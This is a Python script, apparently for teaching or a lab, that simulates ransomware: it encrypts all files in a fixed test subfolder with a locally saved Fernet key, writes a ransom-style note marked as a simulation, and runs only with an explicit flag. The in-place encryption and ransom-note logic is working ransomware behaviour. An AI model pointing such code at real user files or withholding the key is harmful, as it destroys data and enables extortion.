import sys
from pathlib import Path
from cryptography.fernet import Fernet

# Trava de segurança: atua exclusivamente na subpasta arquivos_teste
BASE_DIR = Path(__file__).resolve().parent.parent
TARGET_DIR = BASE_DIR / "arquivos_teste"
KEY_FILE = Path(__file__).resolve().parent / "chave_simulacao.key"


def gerar_chave() -> bytes:
    chave = Fernet.generate_key()
    KEY_FILE.write_bytes(chave)
    return chave


def criptografar_arquivos(chave: bytes) -> list[str]:
    if not TARGET_DIR.exists() or not TARGET_DIR.is_dir():
        raise FileNotFoundError(f"Diretório alvo não encontrado: {TARGET_DIR}")

    fernet = Fernet(chave)
    afetados = []

    for item in TARGET_DIR.iterdir():
        if item.is_file() and item.name != "LEIAME_RESGATE.txt":
            dados_originais = item.read_bytes()
            dados_criptografados = fernet.encrypt(dados_originais)
            item.write_bytes(dados_criptografados)
            afetados.append(item.name)

    return afetados


def criar_nota_resgate(arquivos: list[str]) -> None:
    nota = TARGET_DIR / "LEIAME_RESGATE.txt"
    lista = "\n".join(f" - {nome}" for nome in arquivos)
    conteudo = (
        "=== SIMULAÇÃO CRIPTOGRAFANDO ARQUIVOS COM UM RANSOMWARE ===\n\n"
        "Os arquivos de teste neste diretório isolado foram criptografados.\n"
        "Nenhum arquivo fora de 'arquivos_teste' foi alterado.\n\n"
        "Arquivos afetados na simulação:\n"
        f"{lista}\n\n"
        "Para restaurar os arquivos, execute o script 'decrypt_sim.py'.\n"
    )
    nota.write_text(conteudo, encoding="utf-8")


if __name__ == "__main__":
    if "--executar" not in sys.argv:
        print("Uso seguro: python ransomware/encrypt_sim.py --executar")
        sys.exit(1)

    chave = gerar_chave()
    arquivos_afetados = criptografar_arquivos(chave)
    criar_nota_resgate(arquivos_afetados)

    print(f"[OK] {len(arquivos_afetados)} arquivo(s) criptografado(s) em: {TARGET_DIR}")
    print(f"[OK] Chave salva em: {KEY_FILE}")